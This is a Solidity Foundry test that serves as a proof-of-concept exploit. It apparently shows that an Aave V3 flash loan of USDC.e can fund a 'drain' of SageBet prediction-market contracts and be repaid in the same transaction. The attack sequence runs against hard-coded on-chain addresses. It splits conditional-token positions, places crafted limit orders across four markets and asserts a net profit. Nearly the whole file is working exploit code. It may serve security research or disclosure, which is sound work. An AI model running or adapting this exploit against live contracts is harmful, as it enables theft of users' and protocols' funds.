// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20F { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); }
interface ICTF {
    function splitPosition(address collateralToken, bytes32 parentCollectionId, bytes32 conditionId, uint256[] calldata partition, uint256 amount) external;
    function setApprovalForAll(address operator, bool approved) external;
}
interface IMarketF {
    function conditionId() external view returns (bytes32);
    function limitOrderSell(uint256 outcome, uint256 price, uint256 amountShares) external returns (bytes32);
    function marketBuy(uint256 outcome, uint256 amount, uint256 maxPrice) external;
}
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint256);
}

/// @notice Proves atomic Aave V3 USDC.e flashloan can finance the SageBet drain and be repaid same-tx.
contract AaveFlashProof is Test {
    address constant USDC_E = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant CTF = 0x4D47db23E76c529C0651646633eef69FCe202Ef1;
    address constant AAVE_POOL = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
    address constant ATOKEN_USDC_E = 0x625E7708f30cA75bfd92586e17077590C60eb4cD;
    address constant M0 = 0x7a67A8d70F3316F608519F5AAC3fAfd52e41BE7A;
    address constant M1 = 0x5fddE22b3a6a5B15059f47844f04424D7d981915;
    address constant M2 = 0x77da7f75A998c0Bba3dDe2507393cBAE9B56f20d;
    address constant M3 = 0x6Cf33B87D9818a6135751646c553a8D5F59b13eF;
    uint256 constant LOAN = 1_000_000; // 1.000000 USDC.e

    function _split(bytes32 cond, uint256 amount) internal {
        uint256[] memory partition = new uint256[](2);
        partition[0] = 1; partition[1] = 2;
        ICTF(CTF).splitPosition(USDC_E, bytes32(0), cond, partition, amount);
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata)
        external returns (bool)
    {
        require(msg.sender == AAVE_POOL && initiator == address(this), "bad flashloan");
        require(asset == USDC_E, "bad asset");

        // M0 first using 454k + 10,001
        IMarketF(M0).marketBuy(0, 10_001, 1_000_000);
        _split(IMarketF(M0).conditionId(), 454_000);
        IMarketF(M0).limitOrderSell(0, 100_001, 454_000);
        IMarketF(M0).limitOrderSell(1, 899_999, 454_000);

        // small markets
        uint256[3] memory markets_ = [uint256(0),0,0];
        markets_[0] = uint256(uint160(M1)); markets_[1] = uint256(uint160(M2)); markets_[2] = uint256(uint160(M3));
        uint256[3] memory createPrices = [uint256(800001), 100001, 100001];
        for (uint256 i; i < 3; ++i) {
            address m = address(uint160(markets_[i]));
            _split(IMarketF(m).conditionId(), 973_000);
            IMarketF(m).limitOrderSell(1, createPrices[i], 973_000);
            IMarketF(m).limitOrderSell(0, 1_000_000 - createPrices[i], 973_000);
        }

        // Approve repayment = principal + premium
        IERC20F(USDC_E).approve(AAVE_POOL, amount + premium);
        emit log_named_uint("premium_paid", premium);
        emit log_named_uint("balance_before_repay", IERC20F(USDC_E).balanceOf(address(this)));
        return true;
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155Received.selector;
    }
    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155BatchReceived.selector;
    }

    function test_aave_flashloan_drain() public {
        uint256 forkBlock = vm.envUint("FORK_BLOCK");
        vm.createSelectFork(vm.envString("RPC_URL"), forkBlock);
        emit log_named_uint("fork_block", forkBlock);
        emit log_named_uint("aave_premium_bps", IAavePool(AAVE_POOL).FLASHLOAN_PREMIUM_TOTAL());
        emit log_named_uint("aToken_USDC_e_liquidity", IERC20F(USDC_E).balanceOf(ATOKEN_USDC_E));

        IERC20F(USDC_E).approve(CTF, type(uint256).max);
        IERC20F(USDC_E).approve(M0, type(uint256).max);
        ICTF(CTF).setApprovalForAll(M0, true);
        ICTF(CTF).setApprovalForAll(M1, true);
        ICTF(CTF).setApprovalForAll(M2, true);
        ICTF(CTF).setApprovalForAll(M3, true);

        uint256 bal0 = IERC20F(USDC_E).balanceOf(address(this));
        IAavePool(AAVE_POOL).flashLoanSimple(address(this), USDC_E, LOAN, "", 0);
        uint256 bal1 = IERC20F(USDC_E).balanceOf(address(this));
        // No initial balance: final == net profit after repaying loan+premium.
        uint256 profit = bal1 - bal0;
        emit log_named_uint("flashloan_amount", LOAN);
        emit log_named_uint("net_profit_after_repay_raw", profit);
        assertEq(bal0, 0, "test starts with zero USDC.e");
        assertGt(profit, 1_800_000, "profit should be ~1.823M raw after 500 raw premium");
    }
}
